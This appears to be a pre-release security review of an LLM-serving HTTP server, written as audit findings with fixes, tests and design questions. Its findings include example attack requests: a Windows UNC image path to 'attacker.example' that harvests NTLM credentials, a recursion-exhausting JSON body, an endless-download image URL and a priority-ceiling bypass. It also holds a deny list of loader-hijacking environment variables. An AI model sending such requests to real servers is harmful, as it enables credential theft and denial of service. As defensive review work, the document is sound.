# R7 (1.2.5) — security review of the server before release

Reviewer: coder (this worktree). Scope: `serve/server.py`, `serve/frontend.py`, `serve/telemetry.py`,
the web page (`serve/web/`), uploads/images, `/models/load`, settings writes, update/restart actions.
Base: `61c304316` (dev, saguaro/qfn-first). Nothing here touches `engines/qfn`, so `serve/qfn_engine.py`
was not re-extracted and is byte-unchanged. No GPU was used; all servers under test bound 127.0.0.1.

## 1. Verdict

The server's core gates hold: every route that changes state or reveals config/conversations requires
the API key; the key compare is constant-time; the `allow` list is enforced before any byte of the
request is read, handles IPv6-mapped IPv4, and X-Forwarded-For is never consulted for access; per-key
priority is capped as documented **except** through the Monitor's conversation-priority endpoint.
Four real defects were found and fixed (one commit each, one test module); the rest of the plan's
list checked clean, and the design questions for the manager are at the end.

## 2. Findings fixed (file:line, request, severity)

### F1 — the conversation-priority control bypassed the per-key ceiling (medium)
`serve/server.py`, route `POST /api/conversations/<id>/priority` (was line 9032-9040; now 9067-9090).
A key configured as `{"key": "sk-agent-two", "priority": "low", "max_priority": "low"}` could ask
above its ceiling via this endpoint, and a conversation's level *beats* every request's body, header
and config default (`Service` takes `stat.conv.priority` over the request level), so it escaped exactly
what `max_priority` exists to cap (base `check_request`, now `serve/server.py:3720`). Request:

    POST /api/conversations/7/priority HTTP/1.1
    Host: 192.168.40.5:8095
    Content-Type: application/json
    Authorization: Bearer sk-agent-two

    {"priority": "high"}

Before: `200 {"priority": "high"}` — that conversation's turns queued at high. After: the asked level
is held to the ceiling of the key that authenticated the request (`200 {"priority": "low"}`), matching
how `check_request` holds a request's own level; plain keys, no-ceiling entries and keyless servers
behave exactly as before, and a bad level still gets the same 400. (Note: the endpoint remains a
*shared* control — see design question Q3.)

### F2 — deeply nested JSON dropped the connection instead of answering (low)
`serve/server.py`, `do_POST`/`_mapi_post` exception chains (base 9164 / 8336; now the `RecursionError`
catches at 9210 and 8367). `json.loads` of a body nested past Python's recursion depth raises
`RecursionError`, which no handler caught (`ValueError`/`TypeError`/... do not cover it): socketserver
printed a traceback and reset the connection with no HTTP status, per attempt. Request:

    POST /v1/chat/completions
    Authorization: Bearer <key>
    Content-Type: application/json

    [[[[ ... ]]]]        # e.g. 200000 open + close brackets

Same for `/settings` and (via `_mapi_post`'s own `json.loads`, reached from `do_DELETE` too)
`DELETE /api/delete`, and for a `tool_calls[].function.arguments` string that the DeepSeek dialect
re-parses (`serve/frontend.py:581-587`). Now all answer `400 "the request body is nested too deeply
to read"`; no traceback, no dropped connection. (`do_DELETE`/`/api/delete` parses inside
`_mapi_post`, outside `do_POST`'s try, hence the second catch.)

### F3 — the server's own image/video download had no size limit (medium)
`serve/server.py`, `Vision.load` (base 2906-2909; now 2917-2930). A request may name an `http(s)://`
image or video URL and the *server* fetches it — with `r.read()`, unbounded. Against an endless or
huge endpoint it pulled any number of bytes into RAM (OOM of the box, engine included) — past the
256 MiB `body_limit()` that every request body is held to. Request (vision model, key required):

    POST /v1/chat/completions
    {"messages": [{"role": "user", "content": [
      {"type": "image_url", "image_url": {"url": "http://198.51.100.7/endless.png"}}]}]}

The download now reads in 1 MiB pieces and stops at `body_limit()` (400, message naming
`SAGUARO_MAX_BODY_MIB`). Precedent: the QFN engine's loader already capped its download at
`IMAGE_URL_MAX` (32 MiB, `serve/qfn_engine.py:2949`) — see design question Q1 on which limit the
shared server should use.

### F4 — `Vision.load` read network paths: NTLM credential leak on Windows (high, Windows)
`serve/server.py`, `Vision.load` local-file branch (base 2910-2913; now 2931-2944). An image source of
`\\host\share\x.png` (or `//host/share/...`, `\??\UNC\...`, `file://host/...`) passed straight to
`os.path.isfile`/`read_bytes`. On Windows the first look at such a path makes the machine connect and
sign in with the user's NTLM credentials — an arbitrary key holder could harvest hashes from any host
they name, and read any local file too. Request (key required):

    {"image_url": {"url": "\\\\attacker.example\\share\\x.png"}}

The QFN engine's own loader had refused these first (`network_path` in `serve/qfn_engine.py`, from
`engines/qfn/serve/server.py`); the shared server now has the same helper and the same refusal
(`serve/server.py:2793`, `2931-2943`), plus QFN's OSError wrap so a vanished picture is a clean 400.
On Linux the SMB vector does not exist and `//host/...` was only a local read — the refusal is
applied uniformly, as in QFN, and local paths keep working (test covers both).

## 3. Checked clean (no change; base line numbers where cited)

- **Auth**: `hmac.compare_digest` for every key compare, both handlers (`server.py:8673`/`10156`).
  `do_POST` gates every route on `_authorized()` before any body read (`9034`); `do_GET` checks per
  route (`/metrics`, `/metrics/prometheus`, `/settings`, `/mcp`, `/api/*` dashboard reads, `/status`,
  `/v1/models`, `/props`, `/slots`, `/v1/status`, `/v1/strata/stream`, `/models/sse` `8616`);
  `do_DELETE` and `/v1/responses*` gate (owner = SHA-256 of the key; `public` only keyless). Open by
  design and secret-free: `/health` (reports `api_key: true/false`, never the key), `/` + `/web/*` +
  `/fonts/*`. `X-Saguaro-Priority`/body `priority` accept only the three names; the handler stamps
  and *overwrites* the internal `_key_priority`/`_key_max_priority` fields whenever the entry carries
  them (`9266-9281`), so body-injected `_*` fields cannot lift anything (the cap can only lower).
  The model-API "manage" actions (pull/delete/switch) need the key, or - keyless - loopback
  (`_mapi_gate` `8291-8302`).
- **allow list**: checked in `Server.verify_request` (`9707`), i.e. by socketserver between `accept()`
  and any read — "closed before a byte is read" holds; no page, no status, one log line per address.
  `client_allowed` (`8066`) maps `::ffff:a.b.c.d` to IPv4, strips IPv6 scope ids, refuses
  unparseable addrs, and matches version-consistently. Loopback is always let in (documented).
- **X-Forwarded-For**: not read by the access path anywhere (`verify_request`, `_authorized`,
  `_mapi_gate` use `client_address` only). The only XFF consumer is `serve/logctx.py:184
  client_ip`, a logging helper that trusts the header only when the peer is inside a configured
  `trusted_proxies` network — and it is not wired into `serve/server.py` at all. Nothing trusts XFF.
- **Path traversal**: config names must match `^(?:saguaro-|maya-)[^/\\]+\.json$`
  (`tools/config_names.py:28`, used by `_model_path` `4416`) or be rejected by `find_config`
  (`model_api.py:51`: no `/`, no `\`, no leading `.`); `/web/*` and `/fonts/*` refuse `/`, `\` and
  whitelist extensions (`8804-8843`); `delete_leftover` only ever deletes an item from the
  server-computed leftovers list (`models.py:1567-1578`).
- **Config writes / exe-args**: `models.apply` accepts only per-family whitelisted setting names and
  can never write `exe`/`args`; env writes reject loader-hijacking names (`LD_*`, `DYLD_*`,
  `PYTHON*`, `PATH`, `IFS`, `BASH_ENV`, ... `models.py:81`). Every settings/port/network/turbo/model
  write: API key + `_own_page` (application/json, no foreign Origin). Update and start-again routes:
  key + own page + `SAGUARO_RESTART_ON_UPDATE` only; `update.py` runs fixed `git` argv, tags
  validated (`^v?\d+\.\d+\.\d+$`), `--ff-only`; **no `shell=True`, `os.system` or `os.popen` in
  serve/*.** `model_pull` accepts only catalog-whitelisted ids and runs a list argv.
- **Sizes / slow clients**: `Content-Length` > limit answered 413 *before* reading; chunked bodies
  accumulated with the same limit; `request_timeout()` (300 s, `SAGUARO_REQUEST_TIMEOUT_S`) bounds
  every single socket read/write, so a slow client holds a thread per *operation*, not forever.
  Data-URL images, tool args and everything else ride under the 256 MiB body cap. (The URL download
  now caps too — F3.)
- **Web page**: markdown escapes the text first and formats after (`serve/web/md.js inline()`), so
  model output, chat titles and labels rendered through it cannot inject HTML; links are rewritten
  only for `http(s)://` (no `javascript:`); the HTML Preview runs in a sandbox frame without
  `allow-same-origin`; titles/rows render through preact's escaping templates (the only `innerHTML`
  writes are static strings); `index.html`/JS embed no secrets (the key lives in the browser's own
  localStorage); `/api/report` masks env entries matching `key|token|secret|password`.
- **Telemetry/update**: `serve/telemetry.py` performs no network I/O (local sampler only); the
  updater's only egress is `api.github.com` for the release check (opt-out `SAGUARO_UPDATE_CHECK=0`).
- **CORS**: off unless configured, `/v1/*` only, preflight carries no credentials.

## 4. Files changed / commits

| commit | fix | files |
|---|---|---|
| `3c4f28b01` | F1 conversation-priority ceiling | `serve/server.py`, `serve/test_security.py` (new) |
| `6cc8ef67e` | F2 deep-JSON 400 | `serve/server.py`, `serve/test_security.py` |
| `d7a2aa9a6` | F3 media download size cap | `serve/server.py`, `serve/test_security.py` |
| `54c04bcc3` | F4 network image paths refused | `serve/server.py`, `serve/test_security.py` |

`serve/test_security.py` is new (one class per finding, six tests); `serve/server.py` is the only
product file changed. `serve/qfn_engine.py` untouched (no `engines/qfn` source changed; nothing to
re-extract).

## 5. Tests run (CPU only, one module at a time, `/opt/llm/saguaro/.venv/bin/python -m unittest …`)

- `serve.test_security` — 6 tests, OK (run after each fix; final run 6/6 OK)
- `serve.test_priority` — 95 tests, OK (after F1, which touches the priority route)
- `serve.test_server` — 214 tests, OK (after F1–F3 and re-run after F4)

No GPU test was run. For the release card round, if the manager wants end-to-end cover for the
touched code: a real-pack vision request with a `data:` URL picture (GLM/DS4/Hy4/MiniMax picture
paths exercise `Vision.load`/`normalize` — behavior for `data:` is unchanged) and one ordinary
priority run; nothing in the four fixes needs GPU-only proof.

## 6. Open questions / design questions for the manager

- **Q1 (request-named media sources)**: an image/video source may be a URL the *server* fetches
  (LAN SSRF / port-scanning via error and timing differences, cloud metadata endpoints) or a
  *local file path* the server's user can read (a PNG on disk can even be transcribed by the model).
  Documented OpenAI-style behavior, key required — but on a LAN-reachable server consider an opt-out
  config (e.g. `"image_sources": "data-only"`), and decide the download cap: the shared server now
  follows `body_limit()` (256 MiB) while QFN's loader caps at 32 MiB — a dedicated, smaller key may
  be the better choice for both.
- **Q2 (multi-key trust model)**: `/metrics`, the conversation rows and the stream jobs are visible
  to *every* key (ids are uuid4, but any key holder reads any other's Monitor rows). Fine if all
  keys are one operator's; a per-key dashboard would be a feature.
- **Q3 (conversation priority is a shared control)**: any key can retune any Monitor row — F1 keeps
  it inside the acting key's own ceiling, but a keyless or uncapped page can still move another
  client's conversation. Restrict the control (operator-only flag) or document it.
- **Q4 (thread per connection)**: no concurrency cap; `SAGUARO_HTTP_BACKLOG` bounds the accept
  queue only. The `allow` list bounds who can get in.
- **Q5 (informational)**: `BaseHTTPRequestHandler` sends a `Server:` header naming the Python
  version; `/health` is open by design and names the model/version; loopback is always accepted
  even with a restrictive `allow`. All deliberate today — listed so they are deliberate on record.
